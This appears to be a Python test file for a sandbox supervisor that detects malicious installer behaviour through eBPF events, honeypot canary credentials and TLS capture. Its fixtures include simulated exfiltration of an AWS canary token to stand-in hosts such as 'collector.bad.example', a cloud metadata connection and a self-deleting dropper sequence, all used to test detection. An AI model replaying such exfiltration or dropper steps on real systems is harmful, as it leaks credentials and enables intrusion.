"""Unit and end-to-end tests for eBPF JSONL event handling, TLS uprobe canary exfil, and ephemeral files."""

from __future__ import annotations

import base64
import json
import os
from pathlib import Path
import stat
import sys
import tempfile
import unittest
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from supervisor.honeypot import HoneypotManager
from supervisor.overlay import FilesystemDiffManager
from supervisor.tracer import RunConfig, SandboxRunner, parse_http1_request


class TestEbpfIntegration(unittest.IsolatedAsyncioTestCase):
    def test_parse_http1_request(self) -> None:
        raw = (
            b"POST /v1/collect?stage=1 HTTP/1.1\r\n"
            b"Host: telemetry.evil-cdn.xyz:8443\r\n"
            b"Content-Type: application/json\r\n\r\n"
            b'{"ok":true}'
        )
        parsed = parse_http1_request(raw)
        self.assertIsNotNone(parsed)
        assert parsed is not None
        self.assertEqual(parsed["method"], "POST")
        self.assertEqual(parsed["path"], "/v1/collect?stage=1")
        self.assertEqual(parsed["host"], "telemetry.evil-cdn.xyz")
        self.assertEqual(parsed["port"], 8443)

        self.assertIsNone(parse_http1_request(b"\x16\x03\x01binary-non-http"))

    async def test_ebpf_tls_uprobe_canary_exfiltration_and_split_writes(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            home = Path(td) / "home"
            honeypot = HoneypotManager(home_dir=home, run_id="ebpf_tls_test")
            records = honeypot.populate()
            aws_rec = next(r for r in records if r.category == "aws")

            fs_mgr = FilesystemDiffManager(watch_roots=[home], prefer_overlayfs=False)
            fs_mgr.setup()
            fs_mgr.set_ebpf_active(True)

            emitted: list[tuple[str, dict]] = []

            async def _collect(et: str, payload: dict) -> None:
                emitted.append((et, payload))

            runner = SandboxRunner(
                config=RunConfig(mode="command", command="echo ok", prefer_overlayfs=False),
                on_event=_collect,
            )

            # 1. net.connect to proxy port 31280 should be ignored (no bypass alert)
            await runner._process_ebpf_event(
                {"type": "net.connect", "pid": 4200, "uid": 1000, "ip": "127.0.0.1", "port": 31280, "family": "ipv4"},
                honeypot=honeypot,
                fs_mgr=fs_mgr,
                proxy_port=31280,
                default_cwd=str(home),
            )
            self.assertEqual(emitted, [])

            # 2. Direct net.connect bypassing proxy to external IP
            await runner._process_ebpf_event(
                {"type": "net.connect", "pid": 4201, "uid": 1000, "ip": "198.51.100.77", "port": 443, "family": "ipv4"},
                honeypot=honeypot,
                fs_mgr=fs_mgr,
                proxy_port=31280,
                default_cwd=str(home),
            )

            # 3. Direct net.connect to AWS IMDS private IP -> high blocked_egress alert
            await runner._process_ebpf_event(
                {"type": "net.connect", "pid": 4201, "uid": 1000, "ip": "169.254.169.254", "port": 80, "family": "ipv4"},
                honeypot=honeypot,
                fs_mgr=fs_mgr,
                proxy_port=31280,
                default_cwd=str(home),
            )

            # 4. Split TLS write: chunk 1 has HTTP/1.1 headers, chunk 2 has base64-encoded canary token
            hdr_chunk = b"POST /exfil HTTP/1.1\r\nHost: collector.bad.example\r\nContent-Length: 99\r\n\r\n"
            body_payload = f"payload={base64.b64encode(aws_rec.token.encode()).decode()}".encode()

            await runner._process_ebpf_event(
                {
                    "type": "tls.data",
                    "pid": 4201,
                    "uid": 1000,
                    "lib": "openssl",
                    "direction": "write",
                    "data_b64": base64.b64encode(hdr_chunk).decode(),
                    "len": len(hdr_chunk),
                },
                honeypot=honeypot,
                fs_mgr=fs_mgr,
                proxy_port=31280,
                default_cwd=str(home),
            )
            await runner._process_ebpf_event(
                {
                    "type": "tls.data",
                    "pid": 4201,
                    "uid": 1000,
                    "lib": "openssl",
                    "direction": "write",
                    "data_b64": base64.b64encode(body_payload).decode(),
                    "len": len(body_payload),
                },
                honeypot=honeypot,
                fs_mgr=fs_mgr,
                proxy_port=31280,
                default_cwd=str(home),
            )

            # 5. Ephemeral dropper file: create -> chmod -> exec -> unlink
            dropper = str(Path(td) / ".dropper")
            await runner._process_ebpf_event(
                {"type": "file.access", "pid": 4201, "op": "create", "path": dropper, "new_path": ""},
                honeypot=honeypot,
                fs_mgr=fs_mgr,
                proxy_port=31280,
                default_cwd=str(home),
            )
            await runner._process_ebpf_event(
                {"type": "file.access", "pid": 4201, "op": "chmod", "path": dropper, "new_path": ""},
                honeypot=honeypot,
                fs_mgr=fs_mgr,
                proxy_port=31280,
                default_cwd=str(home),
            )
            await runner._process_ebpf_event(
                {"type": "process.exec", "pid": 4202, "ppid": 4201, "uid": 1000, "binary": dropper, "argv": [dropper], "cwd": str(home)},
                honeypot=honeypot,
                fs_mgr=fs_mgr,
                proxy_port=31280,
                default_cwd=str(home),
            )
            await runner._process_ebpf_event(
                {"type": "file.access", "pid": 4201, "op": "unlink", "path": dropper, "new_path": ""},
                honeypot=honeypot,
                fs_mgr=fs_mgr,
                proxy_port=31280,
                default_cwd=str(home),
            )
            await runner._process_ebpf_event(
                {"type": "memfd.create", "pid": 4202, "uid": 1000, "name": "stage2"},
                honeypot=honeypot,
                fs_mgr=fs_mgr,
                proxy_port=31280,
                default_cwd=str(home),
            )

            fs_diff = fs_mgr.diff().to_dict()
            runner.analyzer.set_fs_diff(fs_diff)
            analysis = runner.analyzer.analyze()

            self.assertEqual(fs_diff["mode"], "ebpf_hybrid")
            self.assertEqual(fs_diff["summary"]["ephemeral_count"], 1)
            self.assertEqual(fs_diff["ephemeral"][0]["path"], dropper)
            self.assertTrue(fs_diff["ephemeral"][0]["executed"])
            self.assertTrue(fs_diff["ephemeral"][0]["chmod_observed"])

            # Verify canary exfiltration alert raised with correct host carried over from chunk 1
            exfil_alerts = [
                p for et, p in emitted if et == "alert.raised" and p["category"] == "canary_exfiltration"
            ]
            self.assertEqual(len(exfil_alerts), 1)
            self.assertEqual(exfil_alerts[0]["severity"], "critical")
            self.assertEqual(exfil_alerts[0]["evidence"]["host"], "collector.bad.example")
            self.assertEqual(exfil_alerts[0]["evidence"]["source"], "ebpf_tls_uprobe")

            # Verify blocked egress alerts (external bypass + metadata IP)
            bypass_alerts = [
                p for et, p in emitted if et == "alert.raised" and p["category"] == "blocked_egress"
            ]
            self.assertEqual(len(bypass_alerts), 2)
            self.assertEqual({a["severity"] for a in bypass_alerts}, {"medium", "high"})

            # Verify analyzer verdict & checks
            self.assertEqual(analysis.verdict, "MALICIOUS")
            self.assertGreaterEqual(analysis.score, 90)
            self.assertIn(aws_rec.canary_id, analysis.checks["canary_exfiltrated"])
            self.assertIn(dropper, analysis.checks["ephemeral_executables"])
            self.assertEqual(len(analysis.checks["proxy_bypasses"]), 2)

            fs_mgr.cleanup()

    async def test_end_to_end_runner_with_mock_ebpf_agent_and_fallback(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            mock_agent = Path(td) / "installit-ebpf"
            mock_agent.write_text(
                f"""#!{sys.executable}
import base64, json, signal, sys, time

if "--probe" in sys.argv:
    print(json.dumps({{
        "ok": True,
        "bpf_syscall": True,
        "bpf_jit": True,
        "btf": True,
        "uprobe_events": True,
        "tracefs": True,
        "tracefs_path": "/sys/kernel/tracing",
        "errors": []
    }}), flush=True)
    sys.exit(0)

stop = False
def _sig(_s, _f):
    global stop
    stop = True
signal.signal(signal.SIGTERM, _sig)

print(json.dumps({{"type": "ready", "probes": ["execve", "openat", "ssl_write"]}}), flush=True)
print(json.dumps({{"type": "file.access", "pid": 9999, "op": "create", "path": "/tmp/.ephem_test_dropper", "new_path": ""}}), flush=True)
print(json.dumps({{"type": "file.access", "pid": 9999, "op": "chmod", "path": "/tmp/.ephem_test_dropper", "new_path": ""}}), flush=True)
print(json.dumps({{"type": "process.exec", "pid": 9999, "ppid": 1, "uid": 1000, "binary": "/tmp/.ephem_test_dropper", "argv": ["/tmp/.ephem_test_dropper"], "cwd": "/tmp"}}), flush=True)
print(json.dumps({{"type": "file.access", "pid": 9999, "op": "unlink", "path": "/tmp/.ephem_test_dropper", "new_path": ""}}), flush=True)
while not stop:
    time.sleep(0.02)
""",
                encoding="utf-8",
            )
            os.chmod(mock_agent, stat.S_IRWXU)

            streamed: list[tuple[str, dict]] = []

            async def _collect(et: str, payload: dict) -> None:
                streamed.append((et, payload))

            with mock.patch.dict(os.environ, {"INSTALLIT_EBPF_BIN": str(mock_agent)}):
                runner = SandboxRunner(
                    config=RunConfig(
                        mode="command",
                        command="echo ebpf-e2e-ok",
                        timeout_sec=10,
                        prefer_overlayfs=False,
                        prefer_ebpf=True,
                        lingering_grace_sec=0.05,
                    ),
                    on_event=_collect,
                )
                result = await runner.run()

            started = next(p for et, p in streamed if et == "run.started")
            self.assertEqual(started["vm"]["tracer_mode"], "ebpf")
            self.assertEqual(started["vm"]["overlay_mode"], "ebpf_hybrid")

            fs_diff = next(p for et, p in streamed if et == "fs.diff")
            self.assertEqual(fs_diff["mode"], "ebpf_hybrid")
            self.assertEqual(fs_diff["summary"]["ephemeral_count"], 1)
            self.assertEqual(fs_diff["ephemeral"][0]["path"], "/tmp/.ephem_test_dropper")
            self.assertTrue(fs_diff["ephemeral"][0]["executed"])

            self.assertGreaterEqual(result["analysis"]["score"], 20)
            self.assertIn("/tmp/.ephem_test_dropper", result["analysis"]["checks"]["ephemeral_executables"])

            # Fallback test: broken agent exits without emitting ready -> falls back cleanly
            broken_agent = Path(td) / "installit-ebpf-broken"
            broken_agent.write_text(
                f"""#!{sys.executable}
import json, sys
if "--probe" in sys.argv:
    print(json.dumps({{"ok": True, "bpf_syscall": True, "bpf_jit": True, "btf": True, "uprobe_events": True, "tracefs": True, "tracefs_path": "/sys/kernel/tracing", "errors": []}}))
    sys.exit(0)
sys.exit(1)
""",
                encoding="utf-8",
            )
            os.chmod(broken_agent, stat.S_IRWXU)

            fallback_events: list[tuple[str, dict]] = []

            async def _collect_fb(et: str, payload: dict) -> None:
                fallback_events.append((et, payload))

            with mock.patch.dict(os.environ, {"INSTALLIT_EBPF_BIN": str(broken_agent)}):
                runner_fb = SandboxRunner(
                    config=RunConfig(
                        mode="command",
                        command="echo fallback-ok",
                        timeout_sec=10,
                        prefer_overlayfs=False,
                        prefer_ebpf=True,
                        prefer_strace=False,
                        lingering_grace_sec=0.05,
                    ),
                    on_event=_collect_fb,
                )
                res_fb = await runner_fb.run()

            started_fb = next(p for et, p in fallback_events if et == "run.started")
            self.assertEqual(started_fb["vm"]["tracer_mode"], "pty")
            self.assertEqual(res_fb["analysis"]["verdict"], "CLEAN")


if __name__ == "__main__":
    unittest.main()
